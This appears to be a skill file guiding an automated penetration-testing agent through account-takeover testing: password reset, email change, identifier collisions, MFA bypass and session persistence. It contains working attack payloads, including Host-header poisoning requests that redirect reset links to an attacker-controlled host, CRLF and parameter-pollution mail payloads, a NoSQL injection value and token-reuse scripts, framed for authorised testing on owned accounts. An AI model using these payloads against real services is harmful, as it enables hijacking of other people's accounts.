---
name: account-takeover
description: Account takeover testing across password reset, email and phone change, registration collisions, MFA bypass, account linking, and session persistence after credential changes
---

# Account Takeover

Account takeover (ATO) is rarely one bug. It is a weak link somewhere in the identity lifecycle: register → verify → log in → step up (MFA) → recover → change identifiers → link providers → log out. Test every transition with two accounts you control (attacker and victim) and prove control of the victim account end to end.

## Attack Surface

- Password reset / forgot-password and "magic link" login
- Email, phone, and username change flows
- Registration, invitation acceptance, and email verification
- MFA enrollment, challenge, recovery codes, "remember this device"
- Social login / SSO account linking and unlinking (load `protocols/oauth` for OAuth specifics)
- Session handling after password change, logout, and MFA changes
- Support and admin flows: impersonation, manual account recovery, team or org invites

## Reconnaissance

- Map every endpoint that issues or consumes an identity secret: reset tokens, OTPs, verification links, invite tokens, magic links, device-trust cookies
- For each secret record: length and alphabet, lifetime, single-use or not, binding (user, email, session, device), and delivery channel
- Note which identifier is authoritative: user id, email, normalized email, phone, or external `sub`
- Capture full requests in the proxy: hidden parameters (`email`, `user_id`, `redirect`, `callback`) often exist in reset and verify calls even when the UI does not show them

## Key Vulnerabilities

### Password Reset Token Theft or Forgery
- **Host header poisoning:** reset link built from `Host`, `X-Forwarded-Host`, or `Forwarded`. Request the reset for the victim with your host; the emailed link points to you (load `header_injection`)
- **Token in Referer:** reset page loads third-party resources, leaking `?token=` via `Referer`
- **Token in response:** API returns the token or the full link in the body of the reset request
- **Weak tokens:** short numeric codes without rate limits, timestamp or sequential ids, hashes of guessable inputs such as email plus time
- **Not single-use / not expiring:** token works after a successful reset, after a newer token is issued, or days later
- **Not bound to the user:** token issued for account A resets account B when you change `email` or `user_id` in the confirm request

### Recipient Manipulation in Reset Requests
- Parameter pollution: `email=victim@x.com&email=attacker@x.com`, JSON arrays `{"email":["victim@x.com","attacker@x.com"]}`
- Header injection into mail: `victim@x.com%0d%0acc:attacker@x.com`, comma- or semicolon-separated lists
- Typical bug: server looks up the user by the first value but sends the mail to the last value (or to all values)

### Identifier Normalization Collisions
- Case and Unicode: `Victim@X.com` vs `victim@x.com`; IDN vs punycode; fullwidth or homoglyph characters normalized after the uniqueness check (load `semantic_confusion`)
- Provider aliases: `victim+tag@gmail.com`, dots in Gmail local parts
- Trailing whitespace, null bytes, or a trailing dot in the domain
- A colliding identifier can bind the attacker to the victim's account, or make the reset flow target the wrong account

### Pre-Account Takeover
- Attacker registers with the victim's email (unverified). Victim later signs up via SSO or the same email and the accounts merge, leaving the attacker's password or session valid
- An SSO provider that does not verify emails (or an attacker-controlled IdP in a multi-IdP setup) asserts the victim's email → app links it to the existing account
- Unverified email change: set your account's email to the victim's before they register

### Email / Phone Change Flaws
- Change requires no re-authentication or current password
- Confirmation is sent only to the **new** address, or not at all
- Confirmation token is not bound to the specific new value (confirm A, then swap to B)
- Race: concurrent change requests confirm the wrong value (load `race_conditions`)
- IDOR on the change endpoint via `user_id` in the body (load `idor`)

### MFA Bypass
- Direct navigation to post-MFA routes or API calls with the pre-MFA session
- OTP not rate-limited, reusable, or valid across users
- Response manipulation: the client trusts `{"mfa_required": false}` or a status code
- MFA disable or recovery-code regeneration without re-authentication
- Backup codes or SMS fallback weaker than the primary factor
- "Remember device" cookie not bound to the user, or never expires
- Password reset logs the user in and skips MFA

### Session Persistence
- Existing sessions, refresh tokens, and API keys stay valid after password reset or change
- Logout does not revoke server-side sessions or refresh tokens
- Session fixation: session id not rotated on login or privilege change

### OAuth / Social Linking
- Link-account flow vulnerable to CSRF: attacker's provider account linked to the victim's session (load `csrf`)
- Linking based on an unverified email claim from the provider
- `redirect_uri` or `state` weaknesses that leak codes or tokens (load `protocols/oauth`)

## Practical Examples

Replace `app.example.test`, the test accounts, and the field names with what the proxy shows. Every request below targets accounts you created for the test.

### Host Header Poisoning in Password Reset

Use a tagged OAST host as the attacker domain, so a click on the poisoned link (by the victim or a mail scanner) shows up as a hit:

```bash
ATTACKER=$(python3 /workspace/.strix/oast/oast.py url ato-reset)
for h in "Host: $ATTACKER" "X-Forwarded-Host: $ATTACKER" "X-Host: $ATTACKER" "Forwarded: host=$ATTACKER"; do
  curl -sk -o /dev/null -w "%{http_code}  $h\n" https://app.example.test/api/password/forgot \
    -H "Content-Type: application/json" -H "$h" \
    -d '{"email":"victim@yourdomain.test"}'
done
# Read the victim test mailbox: does the link point to $ATTACKER? Then:
python3 /workspace/.strix/oast/oast.py poll --tag ato-reset
```

If plain `Host` is rejected, also try a duplicate `Host` header and an absolute request line (`POST https://app.example.test/api/password/forgot HTTP/1.1` with `Host: $ATTACKER`) via `repeat_request` or raw sockets.

### Recipient Pollution

```http
POST /api/password/forgot HTTP/1.1
Host: app.example.test
Content-Type: application/json

{"email":["victim@yourdomain.test","attacker@yourdomain.test"]}
```

Variants to try one at a time:

```text
email=victim@yourdomain.test&email=attacker@yourdomain.test
email=victim@yourdomain.test,attacker@yourdomain.test
email=victim@yourdomain.test%0d%0aBcc:attacker@yourdomain.test
{"email":"victim@yourdomain.test","email":"attacker@yourdomain.test"}
{"email":{"$ne":null}}   (NoSQL lookups: load nosql_injection)
```

Proof is a reset mail for the **victim's** account arriving in the **attacker's** mailbox.

### Token Binding, Reuse, and Expiry

```python
import requests

BASE = "https://app.example.test"
s = requests.Session()
s.verify = False

# Token issued for the attacker account (copied from the attacker mailbox)
attacker_token = "PASTE_TOKEN"

# 1. Cross-account: attacker's token, victim's identifier
r = s.post(f"{BASE}/api/password/reset", json={
    "token": attacker_token,
    "email": "victim@yourdomain.test",   # also try user_id / username fields
    "password": "Str1x-test-only!",
})
print("cross-account", r.status_code, r.text[:200])

# 2. Reuse: the same token a second time after a successful reset
r = s.post(f"{BASE}/api/password/reset", json={"token": attacker_token, "password": "Str1x-again!"})
print("reuse", r.status_code, r.text[:200])
```

Also request two tokens in a row and check whether the first still works, and whether a token from yesterday's mail is still accepted.

### Token Predictability

Collect a handful of tokens for your own account and compare them:

```python
tokens = ["...", "...", "..."]  # from consecutive reset mails, same account
for t in tokens:
    print(len(t), "digits only" if t.isdigit() else "", t)
# Red flags: numeric and short (<= 8), shared prefixes, values that grow with time,
# hex strings that equal md5/sha1(email + timestamp). Check the last with hashlib.
```

A 6-digit code is only a finding if you show the server lets you try enough codes within its lifetime; measure the lockout with your own account before claiming it.

### Identifier Collisions

```text
Victim@YourDomain.test        case
victim@yourdomain.test%20     trailing space (URL-encoded)
victim@yourdomain.test.       trailing dot in the domain
vıctim@yourdomain.test        dotless i (U+0131), normalizes to "i" in some stacks
victim+ato@yourdomain.test    plus alias
ｖictim@yourdomain.test        fullwidth v (U+FF56)
```

Register (and separately, change your email to) each variant. A finding needs a concrete effect: the variant logs into, links to, or receives the reset for the victim account.

### Session Persistence After Reset

```bash
# 1. Log in as the victim test account and keep the session and refresh token
OLD_COOKIE='session=...'
# 2. Reset the victim's password through the normal flow
# 3. Replay the old session against an authenticated endpoint
curl -sk -o /dev/null -w "%{http_code}\n" https://app.example.test/api/me -H "Cookie: $OLD_COOKIE"
# 200 after the reset = old sessions survive; repeat with the refresh token and any API keys
```

### MFA Step Skipping

After the password step, before entering the OTP, call what the app calls after MFA:

```bash
PRE_MFA='session=...'   # cookie issued after password, before OTP
for path in /api/me /api/account/settings /dashboard; do
  curl -sk -o /dev/null -w "%{http_code} $path\n" "https://app.example.test$path" -H "Cookie: $PRE_MFA"
done
```

Then repeat the OTP submit with the response tampered in the proxy (`"mfa_required": false`, `"success": true`) to see whether only the client enforces MFA.

## Testing Methodology

1. **Create two accounts** (attacker, victim) with mailboxes you control
2. **Inventory identity flows** and every secret they issue (secret, lifetime, single-use, binding)
3. **Reset flow:** Host header variants, recipient pollution, token leakage (response, Referer), token reuse, cross-account token use
4. **Identifier collisions:** register or change to case, Unicode, and alias variants of the victim's email
5. **Change flows:** missing re-auth, confirmation to the wrong address, token not bound to value, races
6. **MFA:** skip-step, brute force against lockout timing, response tampering, recovery paths
7. **Session lifecycle:** confirm revocation of all sessions and tokens after reset, change, and logout
8. **Linking:** CSRF on link endpoints, unverified email claims, pre-account takeover via SSO

## Validation

1. End-to-end proof: starting from attacker-only knowledge (victim's email or username), log into the victim test account or perform an authenticated action as the victim
2. Show each step with request/response evidence and the exact condition that broke (for example, `X-Forwarded-Host` used in the reset link)
3. For token weaknesses, show the token is predictable, reusable, or accepted for another account; entropy estimates alone are not proof
4. For session persistence, show that a pre-reset session or refresh token still works after the reset
5. Use only test accounts you control; never complete a takeover of a real user

## False Positives

- Host header variants accepted by the server, but the emailed link still points to the real domain
- Rate limits per account or IP that make OTP brute force infeasible within the token lifetime
- Normalization collisions that are rejected at registration and at change time
- MFA "bypass" that only reaches pages without sensitive data or actions
- Sessions kept after password change when the user explicitly chose to keep other sessions and the app documents it

## Impact

- Full control of victim accounts: data access, actions as the victim, persistence
- Admin or staff account takeover leading to tenant-wide compromise
- Mass ATO when the flaw is scriptable (predictable tokens, host poisoning without interaction)

## Pro Tips

1. Always test the reset confirm request with a token from account A and identifiers of account B
2. `X-Forwarded-Host`, `X-Host`, `Forwarded: host=` and absolute-URL request lines are worth trying even when `Host` is validated
3. Read the email itself: link host, token format, and whether it includes the user id
4. Registration-time and change-time validation often differ; test identifier collisions in both
5. Treat "logged in after reset" as a separate flow: it frequently bypasses MFA
6. Severity follows required interaction: zero-click ATO (predictable tokens, host poisoning where mail scanners follow links) outranks one-click

## Summary

ATO lives in the transitions of the identity lifecycle. Enumerate every secret the app issues, test its binding, lifetime, and delivery, and prove takeover end to end with two controlled accounts.
